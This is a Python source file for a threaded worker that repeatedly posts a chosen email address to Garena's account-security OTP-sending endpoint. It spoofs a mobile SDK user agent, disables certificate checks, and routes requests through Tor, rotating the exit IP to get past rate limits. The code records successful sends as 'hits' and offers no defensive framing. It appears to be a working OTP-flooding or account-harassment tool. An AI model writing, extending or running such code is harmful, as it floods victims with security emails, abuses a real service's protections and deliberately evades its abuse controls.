import threading
import time
import warnings

import requests

from .tor_ctl import tor_ctl

warnings.filterwarnings('ignore')


class APWorker:
    URL = 'https://100067.connect.garena.com/game/account_security/swap:send_otp'
    HEADERS = {
        'User-Agent': 'GarenaMSDK/4.0.42(M2006C3LII ;Android 10;en;GB;app 1.130.1 2019121038;)',
        'Accept': 'application/json',
        'Content-Type': 'application/x-www-form-urlencoded',
        'Connection': 'close',
    }

    def __init__(self, email, tid, use_tor, stop_event, stats, lock, hits, rate_limit=0.1):
        self.email = email
        self.tid = tid
        self.use_tor = use_tor
        self.stop_event = stop_event
        self.stats = stats
        self.lock = lock
        self.hits = hits
        self.rate_limit = rate_limit

        self._last_req = 0.0
        self._req_lock = threading.Lock()

    def _wait_rate(self):
        with self._req_lock:
            now = time.time()
            gap = now - self._last_req
            if gap < self.rate_limit:
                time.sleep(self.rate_limit - gap)
            self._last_req = time.time()

    def _session(self):
        s = requests.Session()
        if self.use_tor:
            s.proxies = tor_ctl.proxy_dict()
        s.verify = False
        s.timeout = 10
        return s

    def run_once(self):
        if self.stop_event.is_set():
            return

        self._wait_rate()

        if self.use_tor and self.tid % 2 == 0:
            try:
                tor_ctl.rotate_ip()
            except Exception:
                pass

        session = self._session()
        try:
            data = {
                'app_id': '100067',
                'email': self.email,
                'locale': 'en_HK',
            }
            r = session.post(self.URL, data=data, headers=self.HEADERS, timeout=10)

            with self.lock:
                self.stats['sent'] += 1

            if r.status_code == 200:
                try:
                    j = r.json()
                    if j.get('result') == 0:
                        with self.lock:
                            self.stats['ok'] += 1
                            self.hits.append({
                                'mode': 'AP',
                                'email': self.email,
                                'status': 200,
                                'ts': time.time(),
                            })
                    else:
                        with self.lock:
                            self.stats['fail'] += 1
                except Exception:
                    with self.lock:
                        self.stats['fail'] += 1

            elif r.status_code == 429:
                if self.use_tor:
                    try:
                        tor_ctl.rotate_ip()
                    except Exception:
                        pass
                with self.lock:
                    self.stats['fail'] += 1
            else:
                with self.lock:
                    self.stats['fail'] += 1

        except Exception:
            if self.use_tor:
                try:
                    tor_ctl.rotate_ip()
                except Exception:
                    pass
            with self.lock:
                self.stats['fail'] += 1

        finally:
            try:
                session.close()
            except Exception:
                pass
